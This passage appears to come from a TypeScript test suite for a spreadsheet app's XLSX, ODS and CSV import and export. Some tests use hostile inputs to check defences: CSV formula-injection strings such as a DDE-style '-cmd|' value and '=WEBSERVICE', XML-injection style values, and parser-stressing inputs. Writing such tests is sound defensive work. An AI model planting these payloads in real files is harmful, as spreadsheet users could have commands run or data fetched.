		fromOpenFormula(`of:=[${"'".repeat(20001)}`);
		expect(performance.now() - since).toBeLessThan(2000);
		expect(fromOpenFormula("of:=[$'It''s ''new'''.A1]+1")).toBe("'It''s ''new'''!A1+1");
	});
});

describe('LibreOffice’s own files', () => {
	test('formulas with a $, texts in them and widths come back', async () => {
		const book = fresh();
		for (const [name, input] of Object.entries({ A1: '10', B1: '4', C1: '=A1/$B$1', C2: '=IF(A1>0,"yes, B1; ""x"" & <b>","no")', C3: "=SUM(A$1:$B1)+'Other one'!$A$1", C4: '=SUM(A:A)' })) { if (name === 'C3') addSheet(book.data, 'Other one', 3, 3); book.type(name, input); }
		setColumnWidth(book.data, book.id, book.columns[0], 240, by);
		const { bytes } = await save(book, 'ods'), read = await importBook(bytes, 'x.ods'), again = opened(read);
		expect(['C1', 'C2', 'C3', 'C4'].map((name) => again.shown.value(name))).toEqual([2.5, 'yes, B1; "x" & <b>', 14, 10]);
		again.type('A1', '20');
		expect(['C1', 'C3', 'C4'].map((name) => again.shown.value(name))).toEqual([5, 24, 20]);
		expect(Math.abs(columnWidth(again.sheet, again.columns[0]) - 240)).toBeLessThanOrEqual(3);
		expect(read.left).toEqual([]);
	});
	test('its way to write references', () => {
		expect(plainReferences("=[.C$7]+SUM([.$A$1:.B3])+[Costs.$A1]*['My plan'.B2]+SUM([.A:.A];[.B1:.B1048576])+[Costs.A1:Costs.B2]")).toBe("=C$7+SUM($A$1:B3)+'Costs'!$A1*'My plan'!B2+SUM(A:A;B:B)+'Costs'!A1:B2");
	});
	test('only what is there is named', () => {
		expect(openParts('<style:style style:name="a" style:family="table-cell"/><table:table table:name="One"></table:table>').left).toEqual([]);
		expect(openParts('<style:style style:name="a" style:family="table-cell"><style:text-properties fo:font-weight="bold"/></style:style><table:table table:name="One"><table:table-row><table:table-cell><office:annotation office:display="true"/></table:table-cell></table:table-row></table:table>').left).toEqual([{ what: 'notes', count: 1 }, { what: 'looks' }]);
		const more = '<style:style style:name="r" style:family="table-row"><style:table-row-properties style:row-height="2cm" style:use-optimal-row-height="false"/></style:style><style:style style:name="c" style:family="table-cell"><style:text-properties style:font-name="Serif" fo:font-size="14pt"/></style:style><table:table table:name="One" table:print-ranges="One.A1:One.B2"><table:table-row-group><table:table-row/></table:table-row-group></table:table>'
			+ '<table:named-expressions><table:named-range table:name="Rate" table:cell-range-address="$One.$A$1"/><table:named-range table:name="_xlnm.Print_Area" table:cell-range-address="$One.$A$1"/></table:named-expressions><table:data-pilot-tables><table:data-pilot-table table:name="P"/></table:data-pilot-tables>';
		expect(openParts(more, '<config:config-item config:name="VerticalSplitMode" config:type="short">2</config:config-item>').left).toEqual([{ what: 'pivots', count: 1 }, { what: 'names', count: 1 }, { what: 'fonts' }, { what: 'heights' }, { what: 'groups' }, { what: 'panes' }, { what: 'print' }]);
		expect(openParts('', '<config:config-item config:name="VerticalSplitMode" config:type="short">0</config:config-item><config:config-item config:name="ShowGrid" config:type="boolean">true</config:config-item>').left).toEqual([]);
	});
});

describe('the list of what stays behind', () => {
	test('is empty for a plain sheet, and names what is really there', async () => {
		const plain = made({ A1: { t: 'n', v: 1 } }, { '!cols': [{ wpx: 80 }] });
		expect((await importBook(plain, 'plain.xlsx')).left).toEqual([]);
		const full = changed(plain, {
			'xl/worksheets/sheet1.xml': (xml) => xml.replace('<sheetData>', '<sheetViews><sheetView workbookViewId="0"><pane ySplit="1" state="frozen"/></sheetView></sheetViews><sheetData>').replace('</sheetData>', '</sheetData><autoFilter ref="A1:B2"/><conditionalFormatting sqref="A1:A3"><cfRule type="colorScale" priority="1"/></conditionalFormatting><dataValidations count="1"><dataValidation type="list" sqref="B1"/></dataValidations>').replace('<row r="1"', '<row r="1" ht="40" customHeight="1"'),
			'xl/charts/chart1.xml': '<c:chartSpace/>', 'xl/comments1.xml': '<comments><commentList><comment ref="A1"/><comment ref="A2"/></commentList></comments>',
			'xl/workbook.xml': (xml) => xml.replace('</sheets>', '</sheets><definedNames><definedName name="Rate">Data!$A$1</definedName><definedName name="_xlnm.Print_Area" localSheetId="0">Data!$A$1:$B$2</definedName></definedNames>')
		});
		expect((await importBook(full, 'full.xlsx')).left).toEqual([{ what: 'charts', count: 1 }, { what: 'notes', count: 2 }, { what: 'choices', count: 1 }, { what: 'colors', count: 1 }, { what: 'names', count: 1 }, { what: 'heights' }, { what: 'panes' }, { what: 'filters' }, { what: 'print' }]);
		const book = opened(await importBook(plain, 'plain.xlsx'));
		addChart(book.data, book.id, { kind: 'bar', ...book.corners('A1', 'A2') }, by);
		expect((await save(book, 'xlsx', full)).left.map((one) => one.what)).toEqual(['charts', 'notes', 'choices', 'colors', 'names', 'heights', 'panes', 'filters', 'print', 'ownCharts']);
	});
	test('a page setup is named only when somebody chose it', async () => {
		const file = readFileSync(HOUSEHOLD), household = file.buffer.slice(file.byteOffset, file.byteOffset + file.length) as ArrayBuffer;
		// LibreOffice wrote this one, with a page setup nobody asked for.
		expect((await importBook(household, 'household.xlsx')).left).toEqual([{ what: 'notes', count: 1 }, { what: 'results', count: 1, where: 'Household!E7' }]);
		for (const [from, to] of [['orientation="portrait"', 'orientation="landscape"'], ['scale="100"', 'scale="80"'], ['&amp;A</oddHeader>', 'Our house</oddHeader>'], ['Page &amp;P</oddFooter>', 'Page &amp;P of &amp;N</oddFooter>'], ['fitToPage="false"', 'fitToPage="true"']]) {
			const chosen = changed(household, { 'xl/worksheets/sheet1.xml': (xml) => { expect(xml).toContain(from); return xml.replace(from, to); } });
			expect((await importBook(chosen, 'household.xlsx')).left).toContainEqual({ what: 'print' });
		}
	});
	test('a text file holds one sheet and its results', async () => {
		const book = fresh();
		addSheet(book.data, 'Notes', 5, 5);
		book.type('A1', '2');
		book.type('A2', '=A1*2');
		book.look('A1', { bold: true });
		book.look('B1', { format: 'date' });
		book.type('B1', '46386');
		const { bytes, left } = await save(book, 'csv');
		expect(new TextDecoder().decode(bytes).trim()).toBe('2,2026-12-30\n4,');
		expect(left).toEqual([{ what: 'otherSheets', where: 'Notes' }, { what: 'formulas', count: 1 }, { what: 'looks' }]);
	});
});

describe('days, and columns of numbers', () => {
	test('a file that counts from 1904 shows the same days', async () => {
		const file = changed(made({ A1: { t: 'n', v: 44924, z: 'yyyy-mm-dd' } }), { 'xl/workbook.xml': (xml) => (/<workbookPr[^>]*\/>/.test(xml) ? xml.replace(/<workbookPr[^>]*\/>/, '<workbookPr date1904="1"/>') : xml.replace('<sheets>', '<workbookPr date1904="1"/><sheets>')) });
		expect(opened(await importBook(file, 'mac.xlsx')).shown.value('A1')).toBe(44924 + 1462);
	});
	test('a CSV column of nothing but numbers can be added up; codes and mixed columns stay text', async () => {
		const read = async (text: string, name = 'list.csv', sign = ',') => (await importBook(new TextEncoder().encode(text).buffer as ArrayBuffer, name, sign)).sheets[0].cells.map((cell) => cell.literal);
		expect(await read('Item,Price,Code\nTea,2.50,007\nRice,30,012')).toEqual(['Item', 'Price', 'Code', 'Tea', 2.5, '007', 'Rice', 30, '012']);
		expect(await read('Item;Price\nTea;2,50\nRice;30', 'list.csv', ';')).toEqual(['Item', 'Price', 'Tea', 2.5, 'Rice', 30]);
		expect(await read('A\n1\nn/a')).toEqual(['A', '1', 'n/a']);
	});
});

describe('merged cells', () => {
	test('come apart as soon as somebody writes under one', () => {
		const book = fresh();
		joinCells(book.data, book.id, book.corners('A1', 'B2'), by);
		expect(book.merges()).toEqual([[0, 0, 1, 1]]);
		insertAxis(book.data, book.id, 'rows', 1, by);
		expect(at(book.data).merges()).toEqual([[0, 0, 2, 1]]);
		at(book.data).type('B2', 'here');
		expect(at(book.data).merges()).toEqual([]);
	});
	test('joining again replaces what lies there, also what is hidden', () => {
		const book = fresh();
		joinCells(book.data, book.id, book.corners('A1', 'B2'), by);
		book.type('B2', 'here');
		joinCells(book.data, book.id, book.corners('A1', 'B1'), by);
		expect(book.merges()).toEqual([[0, 0, 0, 1]]);
		book.type('B2', '');
		expect(book.merges()).toEqual([[0, 0, 0, 1]]);
		joinCells(book.data, book.id, book.corners('A3', 'B3'), by);
		expect(book.merges()).toHaveLength(2);
	});
});

describe('what only looks like a reference', () => {
	test('a formula filled down moves its cells and nothing else', () => {
		for (const [formula, down, across, said] of [
			["'Q1'!A1*2", 1, 0, "'Q1'!A2*2"], ['Q1!A1+Q1', 1, 0, 'Q1!A2+Q2'], ['IF(C1="Q1",1,0)', 2, 0, 'IF(C3="Q1",1,0)'], ['SUM(Q1!A:A,$1:2)', 1, 1, 'SUM(Q1!B:B,$1:3)'],
			['LOG10(A1)+1E5+$A$1+A$1', 1, 1, 'LOG10(B2)+1E5+$A$1+B$1'], ['SUM(Costs[Q1])+Costs[[#This Row],[Q1]]', 3, 0, 'SUM(Costs[Q1])+Costs[[#This Row],[Q1]]'], ["SUM('Q1:Q3'!B2)+Q1:Q3!B2", 1, 0, "SUM('Q1:Q3'!B3)+Q1:Q3!B3"], ['Rate2024x*A1:B2', 1, 0, 'Rate2024x*A2:B3']
		] as const) expect(filledTo(formula, down, across)).toBe(said);
	});
	test('OpenDocument’s words, there and back', () => {
		for (const [formula, open] of [["'Data'!A1*2", "[$'Data'.A1]*2"], ["SUM('a, b; c'!$A$1:B2,1)", "SUM([$'a, b; c'.$A$1:.B2];1)"], ['IF(A1="x, [.B1]; y",1,2)', 'IF([.A1]="x, [.B1]; y";1;2)'], ['SUM(A:A)', 'SUM([.A$1:.A$1048576])'], ['SUM(2:3)', 'SUM([.2:.3])']]) {
			expect(openFormula(formula)).toBe(open);
			expect(fromOpenFormula(`of:=${open}`)).toBe(formula);
		}
		expect(fromOpenFormula('of:=COM.MICROSOFT.CONCAT([.#REF!];{1;2|3;4})')).toBe('CONCAT(#REF!,{1,2;3,4})');
	});
	test('formulas an Excel file says only once come in right, and go out again', async () => {
		const file = changed(made({ A1: { t: 'n', v: 1 }, A2: { t: 'n', v: 2 }, A3: { t: 'n', v: 3 }, B1: { t: 'n', v: 0, f: 'X' }, C1: { t: 's', v: 'Q1' }, C2: { t: 's', v: 'Q1' }, C3: { t: 's', v: 'Q2' } }), {
			'xl/worksheets/sheet1.xml': (xml) => xml.replace(/<c r="B1".*?<\/c>/, '<c r="B1"><f t="shared" ref="B1:B3" si="0">IF(C1=&quot;Q1&quot;,A1*10,0)</f><v>10</v></c>').replace(/(<c r="C2")/, '<c r="B2"><f t="shared" si="0"/><v>20</v></c>$1').replace(/(<c r="C3")/, '<c r="B3"><f t="shared" si="0"></f><v>0</v></c>$1')
		});
		const book = opened(await importBook(file, 'filled.xlsx'));
		expect(['B1', 'B2', 'B3'].map((name) => book.shown.value(name))).toEqual([10, 20, 0]);
		expect(partOf((await save(book, 'xlsx')).bytes, 'xl/worksheets/sheet1.xml')).toContain('IF(C3=&quot;Q1&quot;,A3*10,0)');
	});
});

describe('OpenDocument files hold what they can', () => {
	test('other sheets, money, days and unusual codes come back', async () => {
		const book = fresh();
		addSheet(book.data, 'My; "plan", 2', 3, 3);
		const codes = ['[$฿-41E]#,##0.00', '[$$-1009]#,##0.00', 'd mmm yyyy', 'd mmm yyyy h:mm', '[h]:mm', '0.0%', '#,##0;[Red]-#,##0', '[$-409]d\\-mmm\\-yy;@', '"Total; "0', '# ?/?', '0.00E+00'];
		codes.forEach((code, i) => { book.type(`A${i + 1}`, '46386.5'); book.look(`A${i + 1}`, lookOfCode(code)); });
		book.type('B1', `='My; "plan", 2'!A1+1`);
		const file = await save(book, 'ods'), again = opened(await importBook(file.bytes, 'x.ods'));
		// Only a file brings codes, and this one isn't there any more.
		expect(file.left).toEqual([{ what: 'elsewhere' }]);
		for (const [i, code] of codes.slice(0, 7).entries()) { const { code: _, ...look } = lookOfCode(code); expect(again.styleOf(`A${i + 1}`)).toMatchObject(look); }
		expect(again.styleOf('A8').format).toBe('date');
		expect(again.shown.value('B1')).toBe(1);
		expect(partOf(file.bytes, 'content.xml')).toContain('table:formula="of:=[$&apos;My; &quot;plan&quot;, 2&apos;.A1]+1"'.replaceAll('&apos;', "'"));
		expect(partOf(file.bytes, 'content.xml')).not.toMatch(/[\ue000-\ue002]/);
	});
	test('a code nobody can end neither hangs nor goes unnamed', async () => {
		const book = fresh();
		book.type('A1', '5');
		book.look('A1', lookOfCode('"abc'));
		book.type('A2', '5');
		book.look('A2', lookOfCode('[>100]0;0.0'));
		expect((await save(book, 'ods')).left.map(({ what }) => what)).toEqual(['elsewhere', 'formats']);
	});
	test('three ways to show a number', () => {
		const said = openStyle('0;-0;"none"', 'N1')!;
		expect(said.match(/style:condition="[^"]*" style:apply-style-name="[^"]*"/g)).toEqual(['style:condition="value()&gt;0" style:apply-style-name="N1P0"', 'style:condition="value()&lt;0" style:apply-style-name="N1P1"']);
		expect(openStyle('00-00', 'N1')).toBeNull();
	});
	test('a text cell can’t pass itself off as a mark', async () => {
		const book = fresh();
		book.type('A1', "'\ue0000\ue001 table:formula=\"of:=\ue0000\ue001\"");
		book.type('B1', '=1+1');
		const { bytes } = await save(book, 'ods');
		expect(partOf(bytes, 'content.xml').match(/of:=1\+1/g)).toHaveLength(1);
	});
});

describe('files from anywhere', () => {
	const merged = (list: string[]) => (xml: string) => xml.replace('</sheetData>', `</sheetData><mergeCells>${list.map((ref) => `<mergeCell ref="${ref}"/>`).join('')}</mergeCells>`);
	test('a thousand merged cells over each other cost nothing and are named', async () => {
		const list = Array.from({ length: 1000 }, (_, i) => `A${i + 1}:T1000`), file = changed(made({ T1000: { t: 'n', v: 1 } }, {}, 'A1:T1000'), { 'xl/worksheets/sheet1.xml': merged(list) }), read = await importBook(file, 'x.xlsx');
		expect(read.left).toEqual([{ what: 'apart', count: 1, where: 'A1' }, { what: 'unmerged', count: 999 }]);
		const { sheet, data } = opened(read), book = snapshot(data).sheets[0], from = performance.now();
		joinedCells(sheet, book.rows, book.columns, book.cells);
		expect(performance.now() - from).toBeLessThan(500);
	});
	test('a merged whole row and one of 27,000 cells are named, at opening and at saving', async () => {
		const file = changed(made({ A1: { t: 's', v: 'Title' } }), { 'xl/worksheets/sheet1.xml': merged(['A1:XFD1', 'A2:C9001', 'B1:C1']) }), read = await importBook(file, 'x.xlsx');
		expect(read.left).toEqual([{ what: 'unmerged', count: 2 }]);
		expect((await save(opened(read), 'xlsx', file)).left).toEqual([{ what: 'unmerged', count: 2 }]);
		const big = fresh(), { id, sheet } = addSheet(big.data, 'Big', 9000, 3), rows = axes(sheet, 'rows'), columns = axes(sheet, 'columns');
		expect(() => joinCells(big.data, id, { r0: rows[0].id, c0: columns[0].id, r1: rows[8999].id, c1: columns[2].id }, by)).toThrow('office.sheets.largest_merge');
	});
	test('the color rule that goes first in the file goes first here', async () => {
		const file = changed(made({ A1: { t: 'n', v: 9 } }), {
			'xl/styles.xml': (xml) => xml.replace(/<dxfs[^>]*\/>|<dxfs.*?<\/dxfs>/, '<dxfs count="2"><dxf><fill><patternFill><bgColor rgb="FF00FF00"/></patternFill></fill></dxf><dxf><font><strike/></font><fill><patternFill><bgColor rgb="FFFF0000"/></patternFill></fill></dxf></dxfs>'),
			'xl/worksheets/sheet1.xml': (xml) => xml.replace('</sheetData>', '</sheetData><conditionalFormatting sqref="A1:A10"><cfRule type="cellIs" operator="equal" dxfId="0" priority="2"><formula>9</formula></cfRule></conditionalFormatting><conditionalFormatting sqref="A1:B10"><cfRule type="cellIs" operator="equal" dxfId="1" priority="1"><formula>9</formula></cfRule></conditionalFormatting>')
		}), read = await importBook(file, 'x.xlsx');
		expect(cfRules(opened(read).sheet).map(({ fill }) => fill)).toEqual(['#ff0000', '#00ff00']);
		expect(read.left).toEqual([{ what: 'other' }]);
	});
	test('everything a sheet had is named', async () => {
		const named = async (parts: Parameters<typeof changed>[1]) => (await importBook(changed(made({ A1: { t: 'n', v: 1 } }), parts), 'x.xlsx')).left.map(({ what }) => what);
		const sheet = 'xl/worksheets/sheet1.xml', before = (more: string) => ({ [sheet]: (xml: string) => xml.replace('<sheetData>', `${more}<sheetData>`) });
		expect(await named(before('<sheetPr><tabColor rgb="FFFF0000"/></sheetPr>'))).toEqual(['view']);
		expect(await named(before('<sheetViews><sheetView showGridLines="0" workbookViewId="0"/></sheetViews>'))).toEqual(['view']);
		expect(await named(before('<sheetViews><sheetView zoomScale="100" showGridLines="true" workbookViewId="0"/></sheetViews>'))).toEqual([]);
		expect(await named({ [sheet]: (xml: string) => xml.replace('<row r="1"', '<row r="1" outlineLevel="1"') })).toEqual(['groups']);
		expect(await named({ 'xl/ctrlProps/ctrlProp1.xml': '<formControlPr/>' })).toEqual(['controls']);
		expect(await named({ [sheet]: (xml: string) => xml.replace('</row>', '<c r="B1" t="inlineStr"><is><r><t>a</t></r><r><rPr><b/></rPr><t>b</t></r></is></c></row>') })).toEqual(['rich']);
		const long = `"${'x'.repeat(120)}"0`;
		expect((await importBook(made({ A1: { t: 'n', v: 1, z: long } }), 'x.xlsx')).left).toEqual([{ what: 'formats' }]);
	});
	test('columns nobody sized are as wide as the file says', async () => {
		const file = changed(made({ A1: { t: 'n', v: 1 } }), { 'xl/worksheets/sheet1.xml': (xml) => xml.replace(/<sheetFormatPr[^>]*\/>/, '').replace(/<cols>.*?<\/cols>/, '').replace('<sheetData>', '<sheetFormatPr defaultColWidth="25" defaultRowHeight="15"/><sheetData>') });
		const book = opened(await importBook(file, 'x.xlsx'));
		expect(columnWidth(book.sheet, book.columns[3])).toBe(180);
	});
	test('any name of a sheet can be saved', async () => {
		for (const name of ['History', "abcdefghijklmnopqrstuvwxyzabcd'efgh", "/'x", "'"]) for (const format of ['xlsx', 'ods']) {
			const { data, id } = fresh();
			(orderedSheets(data)[0].value as Y.Map<unknown>).set('name', name);
			expect((await exportBook(fileBook(data), format, id)).left.map(({ what }) => what)).toEqual(['sheetNames']);
		}
	});
	test('a backup changed by hand puts nothing of its own into the file', async () => {
		const book = fresh();
		book.type('A1', 'x');
		(book.sheet.get('styles') as Y.Map<unknown>).set(cellKey(book.place('A1').row, book.place('A1').column), { align: 'left"><evil/>', fill: '#"/><evil a="', color: 'red' });
		expect(partOf((await save(book)).bytes, 'xl/styles.xml')).not.toContain('evil');
	});
	test('money with the language written out', () => {
		expect(lookOfCode('[$$-en-US]#,##0.00')).toMatchObject({ currency: 'USD' });
		expect(lookOfCode('[$€-de-DE] #,##0.00')).toMatchObject({ currency: 'EUR' });
		expect(lookOfCode('[$$-en-CA]#,##0.00')).toMatchObject({ currency: 'CAD' });
		expect(lookOfCode('[$€-807]#,##0.00')).toMatchObject({ currency: 'EUR' });
	});
});

describe('text files', () => {
	const csv = async (cells: Record<string, string>, look: Record<string, CellStyle> = {}, format = 'csv') => {
		const book = fresh();
		for (const [name, input] of Object.entries(cells)) book.type(name, input);
		for (const [name, style] of Object.entries(look)) book.look(name, style);
		return new TextDecoder().decode((await save(book, format)).bytes);
	};
	test('no program finds a formula in a text, wherever it cuts', async () => {
		expect(await csv({ A1: 'x;=WEBSERVICE(A2)', B1: 'note\r=1+1', C1: 'a;-cmd|x!A1' })).toBe(`"x;'=WEBSERVICE(A2)","note\r'=1+1","a;'-cmd|x!A1"`);
		expect(await csv({ A1: 'a;"=1+1;b' })).toBe(`"a;""'=1+1;b"`);
		expect(await csv({ A1: 'x,=1+1' }, {}, 'tsv')).toBe(`"x,'=1+1"`);
	});
	test('a list in a cell stays a list', async () => {
		expect(await csv({ A1: 'To buy:\n- milk\n- bread, 2' })).toBe('"To buy:\n- milk\n- bread, 2"');
	});
	test('empty rows stay, and no number loses digits', async () => {
		expect(await csv({ A1: '1234.567', A2: '1.005', A3: '2.5', A5: '7' }, { A1: { format: 'number', precision: 0 }, A2: { format: 'number', precision: 2 }, A3: { format: 'number', precision: 2 } })).toBe('1234.567\n1.005\n2.50\n\n7');
	});
	test('a text that begins with = is no sign of an Excel file', async () => {
		const book = opened(await importBook(new TextEncoder().encode('=1+1').buffer as ArrayBuffer, 'x.csv'));
		expect((await save(book)).left).toEqual([]);
	});
});
